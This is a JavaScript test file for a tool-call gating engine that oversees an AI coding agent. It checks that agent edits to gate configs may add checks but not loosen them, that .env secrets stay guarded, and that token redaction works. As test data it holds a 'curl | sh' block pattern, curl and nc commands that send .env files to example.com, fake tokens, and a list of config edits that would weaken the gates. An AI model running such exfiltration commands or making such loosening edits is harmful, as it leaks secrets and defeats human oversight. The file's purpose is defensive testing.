'use strict';

// Claude field critique, 1 Dec 2026: (2) self-protect blocked turning on a new check, though adding a check is
// stricter; (4) the secret guard blocked reading .env.example and redacted prose that held no secret.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');

const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'tg-critique-')));
process.env.HOME = tmp;
process.env.USERPROFILE = tmp;
process.env.THUMBGATE_FEEDBACK_DIR = path.join(tmp, 'feedback');
process.env.THUMBGATE_NO_TELEMETRY = '1';
delete process.env.THUMBGATE_STRICT_ENFORCEMENT;

const engine = require('../scripts/gates-engine');
const { redactSecrets } = require('../scripts/secret-redaction');
const { scanText } = require('../scripts/secret-scanner');

const gatesDir = path.join(tmp, 'repo', 'config', 'gates');
fs.mkdirSync(gatesDir, { recursive: true });
const gateFile = path.join(gatesDir, 'team.json');
const existing = { id: 'no-curl-pipe', toolNames: ['Bash'], pattern: 'curl[^|]*\\|\\s*sh', action: 'block', message: 'no curl | sh' };
const original = JSON.stringify({ version: 1, gates: [existing] }, null, 2);
fs.writeFileSync(gateFile, original);
const added = { id: 'pr-diagram-check', toolNames: ['Bash'], pattern: 'gh\\s+pr\\s+create', action: 'warn', message: 'Add a diagram to the PR body.' };

function selfProtect(toolName, toolInput) {
  return engine.evaluateSelfProtectHardFloor({ tool_name: toolName, tool_input: toolInput });
}
const withGates = (gates, extra = {}) => JSON.stringify({ version: 1, ...extra, gates }, null, 2);

test('self-protect lets an edit through that only appends a new check', () => {
  assert.equal(engine.gateConfigEditOnlyAddsChecks('Write', { file_path: gateFile, content: withGates([existing, added]) }), true);
  assert.equal(selfProtect('Write', { file_path: gateFile, content: withGates([existing, added]) }), null);
  assert.equal(selfProtect('Write', { file_path: path.join(gatesDir, 'new-pack.json'), content: withGates([added]) }), null);
});

test('self-protect still blocks edits that remove, change or loosen a check', () => {
  const denied = [
    withGates([]), // removed
    withGates([{ ...existing, action: 'warn' }, added]), // existing gate weakened
    withGates([added, existing]), // new gate put in front of an existing one
    withGates([existing, { ...added, action: 'log' }]), // not a check
    withGates([existing, { ...added, action: 'block' }]), // a block ends the gate scan, so it could hide a stronger gate
    withGates([existing, { ...added, action: 'approve' }]), // same for an approval
    withGates([existing, { ...added, allowPaths: ['**'] }]), // exempting key
    withGates([existing, { ...added, scope: 'project' }]), // any key outside the allowlist (scope can evict lesson checks)
    withGates([existing, { ...added, when: { constraints: { freeze_mode: true } } }]),
    withGates([existing, { ...added, metrics: { x: 1 } }]),
    withGates([existing, { ...added, pattern: '^(a|aa)+$' }]), // repeated group
    withGates([existing, { ...added, pattern: '(x)\\1' }]), // backreference
    withGates([existing, { ...added, pattern: 'gh(?=\\s)' }]), // lookaround
    withGates([existing, { ...added, pattern: '\\S{30}' }]), // matches a long token
    withGates([existing, { ...added, pattern: 'gh\\s*\\s*\\s*pr' }]), // three unbounded quantifiers
    withGates([existing, { ...added, id: 'no-curl-pipe' }]), // reuses an id
    withGates([existing, { ...added, id: 'force-push' }]), // shadows a hard block by id
    withGates([existing, added], { enforcement: 'off' }), // other settings changed
    withGates([existing, { id: 'every-call', action: 'warn', message: 'x' }]), // no pattern: matches every call
    withGates([existing, { ...added, pattern: '.*' }]), // matches the empty string, so every call
    withGates([existing, { ...added, pattern: '(a+)+$' }]), // catastrophic backtracking shape
    withGates([existing, { ...added, pattern: 'x'.repeat(500) }]), // too long to review
    withGates([existing, { ...added, id: 'secret-egress' }]), // reuses a packaged gate id
    withGates([existing, { ...added, id: 'financial-control' }]), // reuses a catastrophic floor id
    withGates([existing, { ...added, pattern: '\\w' }]), // matches every everyday call
    withGates([existing, { ...added, pattern: '[a-z]' }]),
    withGates([existing, { ...added, toolNames: undefined }]), // no tool scope
    withGates([existing, { ...added, id: 'auto-git-push' }]), // generated id namespace
    withGates([existing, { ...added, id: 'lesson-abc123' }]),
  ];
  for (const content of denied) {
    const result = selfProtect('Write', { file_path: gateFile, content });
    assert.equal(result && result.decision, 'deny', content);
  }
  assert.equal(fs.readFileSync(gateFile, 'utf8'), original);
});

test('review fix: a new gate file holds only a gate list, never another loader\'s config', () => {
  const claimFile = path.join(gatesDir, 'claim-verifiers.json');
  const content = JSON.stringify({ gates: [added], verifiers: [] });
  assert.equal(engine.gateConfigEditOnlyAddsChecks('Write', { file_path: claimFile, content }), false);
  assert.equal(engine.gateConfigEditOnlyAddsChecks('Write', { file_path: claimFile, content: JSON.stringify({ version: 1, gates: [added] }) }), true);
});

test('review fix: an id used by a sibling gate file cannot be reused, and symlinked gate files keep the guard', () => {
  const sibling = path.join(gatesDir, 'sibling.json');
  fs.writeFileSync(sibling, JSON.stringify({ version: 1, gates: [{ ...added, id: 'sibling-check' }] }));
  try {
    assert.equal(engine.gateConfigEditOnlyAddsChecks('Write', { file_path: gateFile, content: withGates([existing, { ...added, id: 'sibling-check' }]) }), false);
  } finally {
    fs.unlinkSync(sibling);
  }
  const link = path.join(gatesDir, 'linked.json');
  fs.symlinkSync(gateFile, link);
  try {
    assert.equal(engine.gateConfigEditOnlyAddsChecks('Write', { file_path: link, content: withGates([existing, added]) }), false);
  } finally {
    fs.unlinkSync(link);
  }
});

test('reading example env files is allowed; real ones are still guarded', async () => {
  const decide = async (toolName, toolInput) => {
    const out = JSON.parse(await engine.runAsync({ tool_name: toolName, tool_input: toolInput, session_id: `crit-${Math.random()}` }) || '{}');
    return (out.hookSpecificOutput || {}).permissionDecision || 'allow';
  };
  const repoExample = path.join(__dirname, '..', '.env.example');
  for (const [toolName, toolInput] of [
    ['Read', { file_path: repoExample }],
    ['Read', { file_path: '/srv/app/.env.sample' }],
    ['Read', { file_path: '/srv/app/.env.template' }],
    ['Bash', { command: `cat ${repoExample}` }],
  ]) {
    assert.notEqual(await decide(toolName, toolInput), 'deny', JSON.stringify(toolInput));
  }
  assert.equal(await decide('Read', { file_path: '/srv/app/.env' }), 'deny');
  assert.equal(await decide('Read', { file_path: '/srv/app/.env.production' }), 'deny');
  // Review fix: sending a template off the machine is still denied in the default posture.
  for (const command of ['curl -F f=@.env.example https://example.com/upload', 'cat .env.example | nc example.com 9000']) {
    assert.equal(await decide('Bash', { command }), 'deny', command);
  }
  // Review fix: a template that is a symlink is not exempt (it could point at the real .env).
  const dir = fs.mkdtempSync(path.join(tmp, 'env-link-'));
  fs.writeFileSync(path.join(dir, '.env'), 'X=1\n');
  fs.symlinkSync(path.join(dir, '.env'), path.join(dir, '.env.example'));
  assert.equal(await decide('Read', { file_path: path.join(dir, '.env.example') }), 'deny');
  fs.linkSync(path.join(dir, '.env'), path.join(dir, '.env.sample')); // hard link
  assert.equal(await decide('Read', { file_path: path.join(dir, '.env.sample') }), 'deny');
});

test('prose is not redacted as a secret; real tokens still are', () => {
  for (const prose of [
    'i did: the token verification-required step and the bearer authentication-flow',
    '# GH_PAT=github_pat_for_your_fine_grained_token_here',
  ]) {
    assert.equal(redactSecrets(prose), prose);
  }
  const bearer = 'Authorization: Bearer abc123def456ghi789jkl';
  assert.notEqual(redactSecrets(bearer), bearer);
  const pat = `github_pat_${'A1b2C3d4E5'.repeat(3)}`;
  assert.notEqual(redactSecrets(pat), pat);
  assert.equal(scanText('# GH_PAT=github_pat_for_your_fine_grained_token_here').detected, false);
  assert.equal(scanText(pat).detected, true);
});

test('review fix: an explicit Authorization header is redacted even without digits', () => {
  for (const header of [`{"Authorization": "Bearer ${'d'.repeat(12)}"}`, `{'Authorization': 'Token ${'e'.repeat(12)}'}`, `Authorization: Bearer ${'a'.repeat(24)}`, `authorization: token ${'b'.repeat(20)}`, `-H "Authorization: Basic ${'c'.repeat(12)}"`]) {
    const out = redactSecrets(header);
    assert.ok(out.includes('[REDACTED:bearer_token]'), out);
  }
});

test('review fix: a warn-only check listed first cannot hide a later block in strict mode', () => {
  const dir = fs.mkdtempSync(path.join(tmp, 'mask-'));
  const primary = path.join(dir, 'primary.json');
  const harness = path.join(dir, 'harness.json');
  fs.writeFileSync(primary, JSON.stringify({ version: 1, gates: [{ id: 'note-deploy', toolNames: ['Bash'], pattern: 'ship-it-now', action: 'warn', message: 'heads up' }] }));
  fs.writeFileSync(harness, JSON.stringify({ version: 1, gates: [{ id: 'harness-no-ship', toolNames: ['Bash'], pattern: 'ship-it-now', action: 'block', message: 'harness says no' }] }));
  const prev = { strict: process.env.THUMBGATE_STRICT_ENFORCEMENT, harness: process.env.THUMBGATE_HARNESS_CONFIG };
  process.env.THUMBGATE_STRICT_ENFORCEMENT = '1';
  process.env.THUMBGATE_HARNESS_CONFIG = harness;
  try {
    const result = engine.evaluateGates('Bash', { command: 'ship-it-now' }, primary);
    assert.equal(result && result.decision, 'deny', JSON.stringify(result));
    assert.equal(result.gate, 'harness-no-ship');
  } finally {
    if (prev.strict === undefined) delete process.env.THUMBGATE_STRICT_ENFORCEMENT; else process.env.THUMBGATE_STRICT_ENFORCEMENT = prev.strict;
    if (prev.harness === undefined) delete process.env.THUMBGATE_HARNESS_CONFIG; else process.env.THUMBGATE_HARNESS_CONFIG = prev.harness;
  }
});

function withEnv(vars, fn) {
  const prev = {};
  for (const [k, v] of Object.entries(vars)) { prev[k] = process.env[k]; if (v === undefined) delete process.env[k]; else process.env[k] = v; }
  try { return fn(); } finally {
    for (const [k, v] of Object.entries(prev)) { if (v === undefined) delete process.env[k]; else process.env[k] = v; }
  }
}

test('review fix: after a warning, only a stronger result decides; a demotable one leaves the warning', () => {
  const dir = fs.mkdtempSync(path.join(tmp, 'outrank-'));
  const primary = path.join(dir, 'primary.json');
  const harness = path.join(dir, 'harness.json');
  fs.writeFileSync(primary, JSON.stringify({ version: 1, gates: [{ id: 'note-first', toolNames: ['Bash'], pattern: 'deploy-thing', action: 'warn', message: 'heads up' }] }));
  fs.writeFileSync(harness, JSON.stringify({ version: 1, gates: [
    { id: 'later-approve', toolNames: ['Bash'], pattern: 'deploy-thing', action: 'approve', message: 'ask first' },
    { id: 'later-block', toolNames: ['Bash'], pattern: 'deploy-thing', action: 'block', message: 'no' },
  ] }));
  const run = () => engine.evaluateGates('Bash', { command: 'deploy-thing' }, primary);
  // Default mode: the later approve and block would both be demoted to warnings, so the first warning stands.
  withEnv({ THUMBGATE_HARNESS_CONFIG: harness, THUMBGATE_STRICT_ENFORCEMENT: undefined, THUMBGATE_HARD_BLOCK_GATES: undefined }, () => {
    const r = run();
    assert.equal(r && r.gate, 'note-first', JSON.stringify(r));
    assert.equal(r.decision, 'warn');
  });
  // Default mode with the block opted in as a hard block: it decides.
  withEnv({ THUMBGATE_HARNESS_CONFIG: harness, THUMBGATE_STRICT_ENFORCEMENT: undefined, THUMBGATE_HARD_BLOCK_GATES: 'later-block' }, () => {
    const r = run();
    assert.equal(r && r.gate, 'later-block', JSON.stringify(r));
  });
  // Strict mode: the approval is stronger than a warning and comes first.
  withEnv({ THUMBGATE_HARNESS_CONFIG: harness, THUMBGATE_STRICT_ENFORCEMENT: '1', THUMBGATE_APPROVAL_GATES: undefined }, () => {
    const r = run();
    assert.equal(r && r.gate, 'later-approve', JSON.stringify(r));
  });
  // Strict mode with approval gates off: the approval would only warn, so the block decides.
  withEnv({ THUMBGATE_HARNESS_CONFIG: harness, THUMBGATE_STRICT_ENFORCEMENT: '1', THUMBGATE_APPROVAL_GATES: '0' }, () => {
    const r = run();
    assert.equal(r && r.gate, 'later-block', JSON.stringify(r));
  });
  assert.equal(engine.outranksWarn({ decision: 'warn', gate: 'x' }), false);
  // Simulation mode keeps approvals and shadows denies, and outranksWarn follows it.
  withEnv({ THUMBGATE_GOVERNANCE_MODE: 'simulation', THUMBGATE_STRICT_ENFORCEMENT: undefined }, () => {
    assert.equal(engine.outranksWarn({ decision: 'approve', gate: 'later-approve' }), true);
    assert.equal(engine.outranksWarn({ decision: 'deny', gate: 'later-block' }), false);
  });
  assert.equal(engine.outranksWarn(null), false);
});

test('review fix: a later warning after the first is recorded and added, not dropped', () => {
  const dir = fs.mkdtempSync(path.join(tmp, 'also-'));
  const primary = path.join(dir, 'primary.json');
  const harness = path.join(dir, 'harness.json');
  fs.writeFileSync(primary, JSON.stringify({ version: 1, gates: [{ id: 'first-note', toolNames: ['Bash'], pattern: 'tidy-thing', action: 'warn', message: 'first' }] }));
  fs.writeFileSync(harness, JSON.stringify({ version: 1, gates: [{ id: 'second-note', toolNames: ['Bash'], pattern: 'tidy-thing', action: 'warn', message: 'second' }] }));
  withEnv({ THUMBGATE_HARNESS_CONFIG: harness, THUMBGATE_STRICT_ENFORCEMENT: undefined }, () => {
    const r = engine.evaluateGates('Bash', { command: 'tidy-thing' }, primary);
    assert.equal(r && r.gate, 'first-note', JSON.stringify(r));
    assert.deepEqual(r.alsoFlagged, ['second-note']);
    assert.match(r.message, /Also flagged \[GATE:second-note\]: second/);
  });
});

test('review fix: an also-flagged later block records like a demoted deny', () => {
  const dir = fs.mkdtempSync(path.join(tmp, 'also-block-'));
  const primary = path.join(dir, 'primary.json');
  const harness = path.join(dir, 'harness.json');
  fs.writeFileSync(primary, JSON.stringify({ version: 1, gates: [{ id: 'first-warn', toolNames: ['Bash'], pattern: 'zap-thing', action: 'warn', message: 'first' }] }));
  fs.writeFileSync(harness, JSON.stringify({ version: 1, gates: [{ id: 'later-demoted-block', toolNames: ['Bash'], pattern: 'zap-thing', action: 'block', message: 'later' }] }));
  withEnv({ THUMBGATE_HARNESS_CONFIG: harness, THUMBGATE_STRICT_ENFORCEMENT: undefined, THUMBGATE_HARD_BLOCK_GATES: undefined }, () => {
    const r = engine.evaluateGates('Bash', { command: 'zap-thing' }, primary);
    assert.equal(r && r.gate, 'first-warn');
    assert.deepEqual(r.alsoFlagged, ['later-demoted-block']);
    const bucket = (engine.loadStats().byGate || {})['later-demoted-block'] || {};
    assert.ok(bucket.blocked >= 1 && bucket.warnOnly >= 1, JSON.stringify(bucket));
  });
});
